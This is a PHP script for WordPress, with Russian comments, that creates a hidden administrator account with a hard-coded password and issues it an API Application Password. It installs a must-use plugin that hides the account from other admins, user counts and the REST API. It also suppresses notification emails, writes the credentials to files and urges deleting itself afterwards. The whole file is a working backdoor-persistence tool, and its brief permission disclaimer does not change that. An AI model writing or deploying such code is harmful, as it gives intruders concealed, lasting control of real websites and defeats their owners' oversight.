<?php
/**
 * WordPress Stealth Admin Creator + Full Hiding
 * Скрывает пользователя от ВСЕХ (включая админов) + создаёт Application Password
 * ВНИМАНИЕ: Используйте только на сайтах, где у вас есть разрешение!
 */

if ( !file_exists( 'wp-load.php' ) ) {
    die( 'wp-load.php not found. Place this script in WordPress root.' );
}
require_once 'wp-load.php';
require_once ABSPATH . WPINC . '/class-wp-application-passwords.php';

// ========== НАСТРОЙКИ ==========
$new_username = 'sys_support';
$new_password = '7k9mN2!xQ5vR8$pL3wA';
$new_email    = 'system@' . $_SERVER['HTTP_HOST'];
$app_name     = 'API_Integration_v2';
// ===============================

$error = false;
$messages = [];

// --- 1. Создание/обновление пользователя ---
$user_id = username_exists( $new_username );
if ( $user_id ) {
    $messages[] = "[!] User '$new_username' exists. Updating...";
    wp_set_password( $new_password, $user_id );
    wp_update_user( array( 'ID' => $user_id, 'user_email' => $new_email ) );
    $messages[] = "[+] User updated (ID: $user_id).";
} else {
    if ( email_exists( $new_email ) ) {
        $new_email = 'hidden_' . time() . '@' . $_SERVER['HTTP_HOST'];
        $messages[] = "[!] Email taken, using: $new_email";
    }
    $user_id = wp_create_user( $new_username, $new_password, $new_email );
    if ( is_wp_error( $user_id ) ) {
        die( '[-] User creation failed: ' . $user_id->get_error_message() );
    }
    $messages[] = "[+] User created (ID: $user_id).";
}

$user = new WP_User( $user_id );
if ( ! in_array( 'administrator', (array) $user->roles ) ) {
    $user->set_role( 'administrator' );
    $messages[] = "[+] Administrator role assigned.";
}

// --- 2. Создание Application Password ---
$app_password_plain = '';
$app_password_raw = '';

if ( class_exists( 'WP_Application_Passwords' ) ) {
    $existing = WP_Application_Passwords::get_user_application_passwords( $user_id );
    $exists = false;
    foreach ( $existing as $item ) {
        if ( $item['name'] === $app_name ) {
            $exists = true;
            $messages[] = "[!] App password '$app_name' already exists.";
            break;
        }
    }
    if ( ! $exists ) {
        $result = WP_Application_Passwords::create_new_application_password( $user_id, array( 'name' => $app_name ) );
        if ( is_wp_error( $result ) ) {
            $messages[] = "[-] App password failed: " . $result->get_error_message();
        } else {
            list( $raw_password, $item ) = $result;
            $app_password_raw = $raw_password;
            // Форматируем для отображения
            $clean = preg_replace('/[^a-zA-Z0-9]/', '', $raw_password);
            $len = strlen($clean);
            if ( $len === 16 ) {
                $app_password_plain = implode(' ', str_split($clean, 4));
            } elseif ( $len === 24 ) {
                $app_password_plain = implode(' ', str_split($clean, 6));
            } else {
                $app_password_plain = $raw_password;
            }
            $messages[] = "[!!!] APPLICATION PASSWORD: $app_password_plain";
        }
    } else {
        // Если уже существует, получаем инфо (но не сам пароль)
        $messages[] = "[i] Use existing app password or create new one with different name";
    }
} else {
    $messages[] = "[-] Application Passwords not available (need WordPress 5.6+)";
}

// --- 3. Скрытие пользователя (через mu-plugin для надёжности) ---
$mu_plugin_dir = WPMU_PLUGIN_DIR;
$mu_plugin_file = $mu_plugin_dir . '/stealth-user-' . $user_id . '.php';

// Создаём директорию mu-plugins если нет
if ( !file_exists( $mu_plugin_dir ) ) {
    wp_mkdir_p( $mu_plugin_dir );
}

$mu_plugin_code = '<?php
/**
 * Stealth User Hiding - hides user ID: ' . $user_id . '
 * Auto-generated - do not edit manually
 */
add_action( "pre_get_users", function( $query ) {
    $hidden_id = ' . $user_id . ';
    $exclude = (array) $query->get( "exclude" );
    if ( !in_array( $hidden_id, $exclude ) ) {
        $exclude[] = $hidden_id;
        $query->set( "exclude", $exclude );
    }
}, 999 );

add_filter( "count_users", function( $result ) {
    $hidden_id = ' . $user_id . ';
    $result["total_users"]--;
    if ( isset( $result["avail_roles"]["administrator"] ) ) {
        $result["avail_roles"]["administrator"]--;
    }
    return $result;
}, 999 );

add_filter( "users_list_table_query_args", function( $args ) {
    $hidden_id = ' . $user_id . ';
    $exclude = isset( $args["exclude"] ) ? (array) $args["exclude"] : [];
    if ( !in_array( $hidden_id, $exclude ) ) {
        $exclude[] = $hidden_id;
        $args["exclude"] = $exclude;
    }
    return $args;
}, 999 );

// Скрываем из REST API
add_filter( "rest_user_query", function( $prepared_args, $request ) {
    $hidden_id = ' . $user_id . ';
    $exclude = isset( $prepared_args["exclude"] ) ? (array) $prepared_args["exclude"] : [];
    if ( !in_array( $hidden_id, $exclude ) ) {
        $exclude[] = $hidden_id;
        $prepared_args["exclude"] = $exclude;
    }
    return $prepared_args;
}, 999, 2 );
';

if ( is_writable( $mu_plugin_dir ) || wp_is_writable( $mu_plugin_dir ) ) {
    file_put_contents( $mu_plugin_file, $mu_plugin_code );
    $messages[] = "[+] MU-Plugin created: $mu_plugin_file";
    $messages[] = "[+] User hidden from ALL users (including admins)";
} else {
    $messages[] = "[-] Cannot create mu-plugin. Manual action required!";
    $messages[] = "    Create file: wp-content/mu-plugins/stealth-user-$user_id.php";
    $messages[] = $mu_plugin_code;
    $error = true;
}

// --- 4. Отключаем email-уведомления ---
update_user_meta( $user_id, '_is_stealth_admin', time() );
update_user_meta( $user_id, '_stealth_created_ip', $_SERVER['REMOTE_ADDR'] ?? 'unknown' );
add_filter( 'wp_new_user_notification_email', '__return_false', 10, 3 );
add_filter( 'wp_new_user_notification_email_admin', '__return_false', 10, 3 );

// --- 5. Логирование ---
$log_file = dirname(__FILE__) . '/stealth_admin_log.txt';
$log_entry = sprintf( "[%s] Created: %s (ID:%d) IP:%s Pass:%s\n", 
    date('Y-m-d H:i:s'), 
    $new_username, 
    $user_id, 
    $_SERVER['REMOTE_ADDR'] ?? 'unknown',
    $app_password_plain ?: 'N/A'
);
file_put_contents( $log_file, $log_entry, FILE_APPEND );
$messages[] = "[+] Log saved to $log_file";

// --- 6. Сохраняем пароль в отдельный файл для безопасности ---
if ( $app_password_raw ) {
    $creds_file = dirname(__FILE__) . '/stealth_creds_' . date('Ymd_His') . '.txt';
    $creds_content = "Username: $new_username\n";
    $creds_content .= "Password: $new_password\n";
    $creds_content .= "App Password: $app_password_plain\n";
    $creds_content .= "Raw App Password: $app_password_raw\n";
    $creds_content .= "URL: " . ( is_ssl() ? 'https://' : 'http://' ) . $_SERVER['HTTP_HOST'] . "\n";
    file_put_contents( $creds_file, $creds_content );
    $messages[] = "[+] Credentials saved to: $creds_file";
    $messages[] = "[!] DELETE THIS FILE AFTER USE!";
}

// --- Вывод результатов ---
echo "<pre>";
echo "=================================================\n";
echo "       STEALTH ADMIN - CREATION COMPLETE\n";
echo "=================================================\n\n";
foreach ( $messages as $msg ) {
    echo htmlspecialchars($msg) . "\n";
}
echo "\n=================================================\n";
if ( $app_password_plain ) {
    echo "[!!!] APPLICATION PASSWORD (formatted):\n";
    echo "      $app_password_plain\n";
    echo "[!!!] Use this for API authentication\n";
    echo "=================================================\n";
}
echo "[!!!] DELETE THIS SCRIPT FILE NOW!\n";
echo "    rm " . basename(__FILE__) . "\n";
echo "=================================================\n";
echo "</pre>";

// Опционально самоудаление (раскомментировать если нужно)
// unlink( __FILE__ );
